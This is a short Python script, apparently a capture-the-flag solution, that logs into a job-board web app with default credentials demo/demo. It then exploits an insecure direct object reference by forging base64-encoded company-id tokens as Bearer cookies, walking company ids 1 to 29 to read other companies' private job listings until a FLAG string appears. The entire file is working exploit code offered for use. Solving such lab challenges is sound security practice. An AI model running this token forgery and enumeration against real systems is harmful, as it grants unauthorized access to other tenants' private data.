import base64, re, sys, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')

class NoRedir(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None
op = urllib.request.build_opener(NoRedir)
# login with default creds demo/demo
try:
    op.open(base + "/token", data=urllib.parse.urlencode({"username": "demo", "password": "demo"}).encode())
except urllib.error.HTTPError as e:
    print("login:", e.code, e.headers.get("location"))
# IDOR: token is base64(company id); forge it for other companies (the admin one shows private jobs)
for cid in range(1, 30):
    tok = base64.b64encode(str(cid).encode()).decode()
    req = urllib.request.Request(f"{base}/company/{cid}/jobs", headers={"Cookie": f'access_token="Bearer {tok}"'})
    try:
        txt = urllib.request.urlopen(req).read().decode()
    except urllib.error.HTTPError:
        continue
    m = re.search(r"FLAG\{[0-9a-f]+\}", txt)
    if m:
        print(m.group(0)); sys.exit(0)
sys.exit(1)
